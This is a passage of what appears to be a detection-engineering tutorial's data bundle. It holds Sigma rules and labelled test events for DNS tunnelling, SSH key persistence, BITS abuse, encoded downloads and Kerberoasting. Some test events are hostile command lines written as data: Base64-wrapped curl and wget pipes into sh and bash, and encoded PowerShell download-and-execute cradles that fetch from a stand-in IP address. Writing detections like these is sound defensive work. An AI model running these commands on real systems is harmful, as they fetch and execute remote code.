`}],"deeper/dns-tunnelling":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`the-first-try`,text:`The first try`},title:`DNS query with a long encoded label`,rule:`title: DNS query with a long encoded label
logsource:
  product: windows
  category: dns_query
detection:
  selection:
    QueryName|re: '^[a-z0-9]{50,}\\.'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An implant sends hex-encoded data in the first label", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "6d79207365637265742066696c652069732068657265206e6f772061.t.example.com"},
  {"_expect": true, "_note": "An implant puts a sequence number in front of the data label", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "0a1f.6d79207365637265742066696c652069732068657265206e6f772062.t.example.com"},
  {"_expect": true, "_note": "An implant sends base32 data in uppercase", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "NV4SA43FMNZGK5BAMZUWYZJANFZSA2DFOJSSA3TPO4QGCYTDMRSWMZ3I.t.example.com"},
  {"_expect": false, "_note": "A browser resolves the intranet", "Image": "C:\\\\Program Files\\\\Google\\\\Chrome\\\\Application\\\\chrome.exe", "QueryName": "intranet.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`any-long-label`,text:`Any long label`},title:`DNS query with a long label`,rule:`title: DNS query with a long label
id: 6a1d3f80-9c27-4e5b-b14a-7f2e0c8d5b31
logsource:
  product: windows
  category: dns_query
detection:
  selection:
    QueryName|re: '[^.]{50,}'
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Security vendor reputation lookups
logsource:
  product: windows
  category: dns_query
filter:
  rules:
    - 6a1d3f80-9c27-4e5b-b14a-7f2e0c8d5b31 # DNS query with a long label
  selection:
    QueryName|endswith: '.reputation.example.net'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An implant sends hex-encoded data in the first label", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "6d79207365637265742066696c652069732068657265206e6f772061.t.example.com"},
  {"_expect": true, "_note": "An implant puts a sequence number in front of the data label", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "0a1f.6d79207365637265742066696c652069732068657265206e6f772062.t.example.com"},
  {"_expect": true, "_note": "An implant sends base32 data in uppercase", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "NV4SA43FMNZGK5BAMZUWYZJANFZSA2DFOJSSA3TPO4QGCYTDMRSWMZ3I.t.example.com"},
  {"_expect": false, "_note": "A browser resolves the intranet", "Image": "C:\\\\Program Files\\\\Google\\\\Chrome\\\\Application\\\\chrome.exe", "QueryName": "intranet.contoso.com"},
  {"_expect": false, "_note": "The antivirus agent checks a file hash against its vendor's reputation service", "Image": "C:\\\\Program Files\\\\Contoso AV\\\\scanner.exe", "QueryName": "4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fc.reputation.example.net"},
  {"_expect": true, "_note": "An attacker hides the vendor domain in the middle of a tunnel name", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "6d79207365637265742066696c652069732068657265206e6f772063.reputation.example.net.t.example.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`short-labels-many-names`,text:`Short labels, many names`},title:`DNS query from a non-browser process`,rule:`title: DNS query from a non-browser process
name: dns_query_non_browser
logsource:
  product: windows
  category: dns_query
detection:
  selection:
    QueryName|contains: '.'
  filter_browser:
    Image|endswith:
      - '\\chrome.exe'
      - '\\msedge.exe'
      - '\\firefox.exe'
  condition: selection and not filter_browser
level: informational
---
title: Many distinct DNS names from one process
correlation:
  type: value_count
  rules:
    - dns_query_non_browser
  group-by:
    - Computer
    - Image
  timespan: 5m
  condition:
    field: QueryName
    gte: 200
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`log_scale@crowdstrike_falcon`,`sqlite`],events:`[
  {"_expect": true, "_note": "An implant resolves one short name in a long run under one parent domain", "Computer": "ws01.contoso.com", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "a91f.c3.t.example.com"},
  {"_expect": true, "_note": "An implant resolves the next short name in the same run", "Computer": "ws01.contoso.com", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "b02e.c3.t.example.com"},
  {"_expect": false, "_note": "A browser resolves a content delivery network host", "Computer": "ws01.contoso.com", "Image": "C:\\\\Program Files\\\\Google\\\\Chrome\\\\Application\\\\chrome.exe", "QueryName": "static.contoso.com"}
]
`,replay:`[
  {"note": "An implant resolves 200 different names in 200 seconds", "alert": true, "every": "1s", "events": [
    {"_times": 200, "Computer": "ws01.contoso.com", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "QueryName": "{n}.c3.t.example.com"}
  ]},
  {"note": "An updater resolves the same name 300 times", "alert": false, "every": "1s", "events": [
    {"_times": 300, "Computer": "ws01.contoso.com", "Image": "C:\\\\Program Files\\\\Contoso\\\\Updater\\\\updater.exe", "QueryName": "updates.contoso.com"}
  ]}
]
`}],"deeper/ssh-keys":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-auditd-rule`,text:`The auditd rule`},title:`SSH key or sshd configuration written`,rule:`title: SSH key or sshd configuration written
id: 2c7e9a14-6f3b-4d58-a1e2-9b0d7c4f6e38
logsource:
  product: linux
  service: auditd
detection:
  selection:
    type: 'SYSCALL'
    key:
      - 'ssh_keys'
      - 'sshd_config'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Puppet manages SSH keys
logsource:
  product: linux
  service: auditd
filter:
  rules:
    - 2c7e9a14-6f3b-4d58-a1e2-9b0d7c4f6e38 # SSH key or sshd configuration written
  selection:
    exe: '/opt/puppetlabs/puppet/bin/ruby'
    auid: '4294967295'
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker appends a key to root's authorized_keys with echo", "type": "SYSCALL", "key": "ssh_keys", "syscall": "openat", "exe": "/usr/bin/bash", "auid": "1003", "uid": "0", "comm": "bash", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker points AuthorizedKeysFile at /var/tmp with sed -i", "type": "SYSCALL", "key": "sshd_config", "syscall": "rename", "exe": "/usr/bin/sed", "auid": "1003", "uid": "0", "comm": "sed", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "The PATH record that belongs to the first event", "type": "PATH", "name": "/root/.ssh/authorized_keys", "nametype": "NORMAL", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "Puppet writes the deploy user's managed keys", "type": "SYSCALL", "key": "ssh_keys", "syscall": "rename", "exe": "/opt/puppetlabs/puppet/bin/ruby", "auid": "4294967295", "uid": "0", "comm": "ruby", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker runs a copy of ruby from /dev/shm to write the key", "type": "SYSCALL", "key": "ssh_keys", "syscall": "openat", "exe": "/dev/shm/ruby", "auid": "1003", "uid": "0", "comm": "ruby", "host": "web01.contoso.com"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`file-events-without-auditd`,text:`File events without auditd`},title:`SSH authorized_keys written`,rule:`title: SSH authorized_keys written
logsource:
  product: linux
  category: file_event
detection:
  selection:
    TargetFilename|endswith: '/.ssh/authorized_keys'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker drops a key file for root", "Image": "/usr/bin/cp", "User": "root", "TargetFilename": "/root/.ssh/authorized_keys", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker uses authorized_keys2, which sshd still reads by default", "Image": "/usr/bin/bash", "User": "root", "TargetFilename": "/root/.ssh/authorized_keys2", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker adds a drop-in that moves AuthorizedKeysFile", "Image": "/usr/bin/tee", "User": "root", "TargetFilename": "/etc/ssh/sshd_config.d/00-keys.conf", "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "A user saves a host key to known_hosts", "Image": "/usr/bin/ssh", "User": "alice", "TargetFilename": "/home/alice/.ssh/known_hosts", "Computer": "web01.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-fixed-file-rule`,text:`The fixed file rule`},title:`SSH authorized_keys or sshd configuration written`,rule:`title: SSH authorized_keys or sshd configuration written
id: 8e4b1d63-2a9f-4c7e-b5d0-3f6a9c2e1b47
logsource:
  product: linux
  category: file_event
detection:
  selection_keys:
    TargetFilename|contains: '/.ssh/authorized_keys'
  selection_sshd:
    - TargetFilename: '/etc/ssh/sshd_config'
    - TargetFilename|startswith: '/etc/ssh/sshd_config.d/'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker drops a key file for root", "Image": "/usr/bin/cp", "User": "root", "TargetFilename": "/root/.ssh/authorized_keys", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker uses authorized_keys2, which sshd still reads by default", "Image": "/usr/bin/bash", "User": "root", "TargetFilename": "/root/.ssh/authorized_keys2", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker adds a drop-in that moves AuthorizedKeysFile", "Image": "/usr/bin/tee", "User": "root", "TargetFilename": "/etc/ssh/sshd_config.d/00-keys.conf", "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "A user saves a host key to known_hosts", "Image": "/usr/bin/ssh", "User": "alice", "TargetFilename": "/home/alice/.ssh/known_hosts", "Computer": "web01.contoso.com"}
]
`}],"deeper/bits-jobs":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`BITS job created by an unexpected process`,rule:`title: BITS job created by an unexpected process
logsource:
  product: windows
  service: bits-client
detection:
  selection:
    EventID: 3
    processPath|endswith: '\\bitsadmin.exe'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator downloads a payload with bitsadmin", "EventID": 3, "jobTitle": "upd", "jobOwner": "CONTOSO\\\\alice", "processPath": "C:\\\\Windows\\\\System32\\\\bitsadmin.exe"},
  {"_expect": true, "_note": "A loader downloads its second stage with Start-BitsTransfer", "EventID": 3, "jobTitle": "BITS Transfer", "jobOwner": "CONTOSO\\\\alice", "processPath": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe"},
  {"_expect": true, "_note": "An implant in AppData creates a job through the COM interface", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "CONTOSO\\\\alice", "processPath": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\EdgeCore\\\\msedgeupd.exe"},
  {"_expect": false, "_note": "Windows Update downloads a cumulative update", "EventID": 3, "jobTitle": "Windows Update", "jobOwner": "NT AUTHORITY\\\\SYSTEM", "processPath": "C:\\\\Windows\\\\System32\\\\svchost.exe"},
  {"_expect": false, "_note": "Google Update downloads a new Chrome build", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "NT AUTHORITY\\\\SYSTEM", "processPath": "C:\\\\Program Files (x86)\\\\Google\\\\Update\\\\GoogleUpdate.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`BITS job created by an unexpected process`,rule:`title: BITS job created by an unexpected process
id: 3e8a1f64-7c2b-4d95-b0a3-9f1e6d2c5a77
logsource:
  product: windows
  service: bits-client
detection:
  selection:
    EventID: 3
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Known BITS clients on Contoso workstations
logsource:
  product: windows
  service: bits-client
filter:
  rules:
    - 3e8a1f64-7c2b-4d95-b0a3-9f1e6d2c5a77 # BITS job created by an unexpected process
  selection:
    processPath:
      - 'C:\\Windows\\System32\\svchost.exe'
      - 'C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe'
      - 'C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator downloads a payload with bitsadmin", "EventID": 3, "jobTitle": "upd", "jobOwner": "CONTOSO\\\\alice", "processPath": "C:\\\\Windows\\\\System32\\\\bitsadmin.exe"},
  {"_expect": true, "_note": "A loader downloads its second stage with Start-BitsTransfer", "EventID": 3, "jobTitle": "BITS Transfer", "jobOwner": "CONTOSO\\\\alice", "processPath": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe"},
  {"_expect": true, "_note": "An implant in AppData creates a job through the COM interface", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "CONTOSO\\\\alice", "processPath": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\EdgeCore\\\\msedgeupd.exe"},
  {"_expect": false, "_note": "Windows Update downloads a cumulative update", "EventID": 3, "jobTitle": "Windows Update", "jobOwner": "NT AUTHORITY\\\\SYSTEM", "processPath": "C:\\\\Windows\\\\System32\\\\svchost.exe"},
  {"_expect": false, "_note": "Google Update downloads a new Chrome build", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "NT AUTHORITY\\\\SYSTEM", "processPath": "C:\\\\Program Files (x86)\\\\Google\\\\Update\\\\GoogleUpdate.exe"},
  {"_expect": false, "_note": "The Edge updater checks for a new browser build", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "NT AUTHORITY\\\\SYSTEM", "processPath": "C:\\\\Program Files (x86)\\\\Microsoft\\\\EdgeUpdate\\\\MicrosoftEdgeUpdate.exe"},
  {"_expect": true, "_note": "The implant renames itself GoogleUpdate.exe but still runs from AppData", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "CONTOSO\\\\alice", "processPath": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Google\\\\Update\\\\GoogleUpdate.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`catching-the-notify-payload`,text:`Catching the notify payload`},title:`Program started by a BITS job notification`,rule:`title: Program started by a BITS job notification
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith: '\\svchost.exe'
    ParentCommandLine|contains: 'BITS'
  filter_main_wer:
    Image:
      - 'C:\\Windows\\System32\\WerFault.exe'
      - 'C:\\Windows\\System32\\WerFaultSecure.exe'
      - 'C:\\Windows\\System32\\wermgr.exe'
      - 'C:\\Windows\\System32\\directxdatabaseupdater.exe'
  condition: selection and not filter_main_wer
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "BITS runs the operator's payload when the job completes", "Image": "C:\\\\Users\\\\Public\\\\p.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentCommandLine": "C:\\\\Windows\\\\System32\\\\svchost.exe -k netsvcs -p -s BITS", "CommandLine": "C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": false, "_note": "The BITS service host reports a crash", "Image": "C:\\\\Windows\\\\System32\\\\WerFault.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentCommandLine": "C:\\\\Windows\\\\System32\\\\svchost.exe -k netsvcs -p -s BITS", "CommandLine": "C:\\\\Windows\\\\System32\\\\WerFault.exe -u -p 1840 -s 512"},
  {"_expect": false, "_note": "The Schedule service starts a task", "Image": "C:\\\\Windows\\\\System32\\\\taskhostw.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentCommandLine": "C:\\\\Windows\\\\System32\\\\svchost.exe -k netsvcs -p -s Schedule", "CommandLine": "taskhostw.exe"}
]
`}],"deeper/encoded":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`the-naive-rule`,text:`The naive rule`},title:`URL hidden in Base64`,rule:`title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \\"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`fixing-it-with-base64offset`,text:`Fixing it with base64offset`},title:`URL hidden in Base64`,rule:`title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \\"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`powershell-and-utf-16`,text:`PowerShell and UTF-16`},title:`Encoded PowerShell fetches a URL`,rule:`title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\\powershell.exe'
      - '\\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_local:
    CommandLine|wide|base64offset|contains:
      - 'http://localhost'
      - 'http://127.0.0.1'
  condition: all of selection_* and not filter_local
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\\\Program Files\\\\PowerShell\\\\7\\\\pwsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Monitor\\\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`excluding-by-parent`,text:`Excluding by parent`},title:`Encoded PowerShell fetches a URL`,rule:`title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\\powershell.exe'
      - '\\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso monitoring agent health checks
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10 # Encoded PowerShell fetches a URL
    - 3b6ab547-8ec2-4991-b9d2-2b06702a48d7 # PowerShell download cradle
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe'
    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\\\Program Files\\\\PowerShell\\\\7\\\\pwsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Monitor\\\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
`}],"deeper/kerberoasting":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`event-4769-during-a-roast`,text:`Event 4769 during a roast`},title:`Kerberoasting with RC4 tickets`,rule:`title: Kerberoasting with RC4 tickets
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4769
    Status: '0x0'
    TicketEncryptionType: '0x17'
  filter_machine:
    TargetUserName|contains: '$@'
  condition: selection and not filter_machine
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker logged on as jsmith requests an RC4 ticket for the SQL service account", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_sql", "TargetUserName": "jsmith@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": false, "_note": "A user opens a share on a file server whose computer account still allows RC4", "EventID": 4769, "Status": "0x0", "ServiceName": "FS01$", "TargetUserName": "amoss@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:192.0.2.51"},
  {"_expect": false, "_note": "A user renews an RC4 ticket-granting ticket with krbtgt", "EventID": 4769, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "amoss@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x60810010", "IpAddress": "::ffff:192.0.2.51"},
  {"_expect": true, "_note": "An attacker running as SYSTEM on WS05 requests an RC4 ticket for the backup service account", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_backup", "TargetUserName": "WS05$@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:198.51.100.41"},
